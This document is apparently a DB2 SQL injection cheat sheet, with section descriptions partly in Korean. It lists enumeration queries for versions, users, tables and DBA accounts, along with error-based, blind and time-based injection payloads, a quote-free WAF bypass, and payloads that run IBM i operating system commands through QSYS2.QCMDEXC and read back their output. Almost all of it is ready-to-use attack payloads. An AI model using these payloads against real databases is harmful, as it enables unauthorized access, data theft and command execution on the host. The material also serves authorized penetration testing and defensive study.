# DB2 Injection

> IBM DB2는 IBM에서 개발한 관계형 데이터베이스 관리 시스템(RDBMS) 제품군입니다. 1980년대에 메인프레임용으로 처음 개발되었고 이후 분산 시스템, 클라우드 환경, 하이브리드 배포 등 다양한 플랫폼과 워크로드를 지원하도록 발전했습니다.

## Summary

* [DB2 Comments](#db2-comments)
* [DB2 Default Databases](#db2-default-databases)
* [DB2 Enumeration](#db2-enumeration)
* [DB2 Methodology](#db2-methodology)
* [DB2 Error Based](#db2-error-based)
* [DB2 Blind Based](#db2-blind-based)
* [DB2 Time Based](#db2-time-based)
* [DB2 Command Execution](#db2-command-execution)
* [DB2 WAF Bypass](#db2-waf-bypass)
* [DB2 Accounts and Privileges](#db2-accounts-and-privileges)
* [References](#references)

## DB2 Comments

| Type | Description |
| ---- | ----------- |
| `--` | SQL comment |

## DB2 Default Databases

| Name      | Description                                                                                       |
| --------- | ------------------------------------------------------------------------------------------------- |
| SYSIBM    | 데이터베이스 객체의 메타데이터를 저장하는 핵심 시스템 카탈로그 테이블입니다.                      |
| SYSCAT    | SYSIBM 테이블의 메타데이터를 편리하게 조회할 수 있는 뷰입니다.                                    |
| SYSSTAT   | DB2 옵티마이저가 쿼리를 최적화할 때 사용하는 통계 테이블입니다.                                   |
| SYSPUBLIC | 모든 사용자에게 권한이 부여된 객체(PUBLIC)의 메타데이터입니다.                                    |
| SYSIBMADM | 데이터베이스 시스템을 모니터링하고 관리하는 관리자용 뷰입니다.                                    |
| SYSTOOLs  | 데이터베이스 관리와 문제 해결에 필요한 도구, 유틸리티, 보조 객체입니다.                           |

## DB2 Enumeration

| Description      | SQL Query                                                                                            |
| ---------------- | ---------------------------------------------------------------------------------------------------- |
| DBMS version     | `select versionnumber, version_timestamp from sysibm.sysversions;`                                   |
| DBMS version     | `select service_level from table(sysproc.env_get_inst_info()) as instanceinfo`                       |
| DBMS version     | `select getvariable('sysibm.version') from sysibm.sysdummy1`                                         |
| DBMS version     | `select prod_release,installed_prod_fullname from table(sysproc.env_get_prod_info()) as productinfo` |
| DBMS version     | `select service_level,bld_level from sysibmadm.env_inst_info`                                        |
| Current user     | `select user from sysibm.sysdummy1`                                                                  |
| Current user     | `select session_user from sysibm.sysdummy1`                                                          |
| Current user     | `select system_user from sysibm.sysdummy1`                                                           |
| Current database | `select current server from sysibm.sysdummy1`                                                        |
| OS info          | `select os_name,os_version,os_release,host_name from sysibmadm.env_sys_info`                         |

## DB2 Methodology

| Description    | SQL Query                                                    |
| -------------- | ------------------------------------------------------------ |
| List databases | `SELECT distinct(table_catalog) FROM sysibm.tables`          |
| List databases | `SELECT schemaname FROM syscat.schemata;`                    |
| List columns   | `SELECT name, tbname, coltype FROM sysibm.syscolumns`        |
| List tables    | `SELECT table_name FROM sysibm.tables`                       |
| List tables    | `SELECT name FROM sysibm.systables`                          |
| List tables    | `SELECT tbname FROM sysibm.syscolumns WHERE name='username'` |

## DB2 Error Based

```sql
-- Returns all in one xml-formatted string
select xmlagg(xmlrow(table_schema)) from sysibm.tables

-- Same but without repeated elements
select xmlagg(xmlrow(table_schema)) from (select distinct(table_schema) from sysibm.tables)

-- Returns all in one xml-formatted string.
-- May need CAST(xml2clob(… AS varchar(500)) to display the result.
select xml2clob(xmelement(name t, table_schema)) from sysibm.tables 
```

## DB2 Blind Based

| Description     | SQL Query                                                                                                                             |
| --------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| Substring       | `select substr('abc',2,1) FROM sysibm.sysdummy1`                                                                                      |
| ASCII value     | `select chr(65) from sysibm.sysdummy1`                                                                                                |
| CHAR to ASCII   | `select ascii('A') from sysibm.sysdummy1`                                                                                             |
| Select Nth Row  | `select name from (select * from sysibm.systables order by name asc fetch first N rows only) order by name desc fetch first row only` |
| Bitwise AND     | `select bitand(1,0) from sysibm.sysdummy1`                                                                                            |
| Bitwise AND NOT | `select bitandnot(1,0) from sysibm.sysdummy1`                                                                                         |
| Bitwise OR      | `select bitor(1,0) from sysibm.sysdummy1`                                                                                             |
| Bitwise XOR     | `select bitxor(1,0) from sysibm.sysdummy1`                                                                                            |
| Bitwise NOT     | `select bitnot(1,0) from sysibm.sysdummy1`                                                                                            |

## DB2 Time Based

Heavy queries, if user starts with ascii 68 ('D'), the heavy query will be executed, delaying the response.

```sql
' and (SELECT count(*) from sysibm.columns t1, sysibm.columns t2, sysibm.columns t3)>0 and (select ascii(substr(user,1,1)) from sysibm.sysdummy1)=68 
```

## DB2 Command Execution

> The QSYS2.QCMDEXC() procedure and scalar function can be used to execute IBM i CL commands.

Using the `QSYS2.QCMDEXC()` on IBM i (previously named AS-400), it is possibile to achieve command execution.

```sql
'||QCMDEXC('QSH CMD(''system dspusrprf PROFILE'')')
```

In many cases, the command output is not returned directly. The following approach works in two steps: first, execute the command and redirect both standard output and standard error to `/tmp/qsh_output.txt` then, read the contents of that file using `QSYS2.IFS_READ_UTF8`.

```sql
QSYS2.QCMDEXC('QSH CMD(''system dspusrprf PROFILE > /tmp/qsh_output.txt 2>&1'')')
SELECT LINE FROM TABLE(QSYS2.IFS_READ_UTF8('/tmp/qsh_output.txt',2147483647,'NONE'))
```

## DB2 WAF Bypass

### Avoiding Quotes

```sql
SELECT chr(65)||chr(68)||chr(82)||chr(73) FROM sysibm.sysdummy1
```

## DB2 Accounts and Privileges

| Description          | SQL Query                                                                        |
| -------------------- | -------------------------------------------------------------------------------- |
| List users           | `select distinct(grantee) from sysibm.systabauth`                                |
| List users           | `select distinct(definer) from syscat.schemata`                                  |
| List users           | `select distinct(authid) from sysibmadm.privileges`                              |
| List users           | `select grantee from syscat.dbauth`                                              |
| List privileges      | `select * from syscat.tabauth`                                                   |
| List privileges      | `select * from SYSIBM.SYSUSERAUTH — List db2 system privilegies`                 |
| List DBA accounts    | `select distinct(grantee) from sysibm.systabauth where CONTROLAUTH='Y'`          |
| List DBA accounts    | `select name from SYSIBM.SYSUSERAUTH where SYSADMAUTH = 'Y' or SYSADMAUTH = 'G'` |
| Location of DB files | `select * from sysibmadm.reg_variables where reg_var_name='DB2PATH'`             |

## References

* [DB2 SQL injection cheat sheet - Adrián - May 20, 2012](https://web.archive.org/web/20211026090110/https://securityetalii.es/2012/05/20/db2-sql-injection-cheat-sheet/)
* [Pentestmonkey's DB2 SQL Injection Cheat Sheet - @pentestmonkey - September 17, 2011](https://web.archive.org/web/20260226035803/https://pentestmonkey.net/cheat-sheet/sql-injection/db2-sql-injection-cheat-sheet)
* [QSYS2.QCMDEXC() - IBM Support - April 22, 2023](https://web.archive.org/web/20230305185053/https://www.ibm.com/support/pages/qsys2qcmdexc)
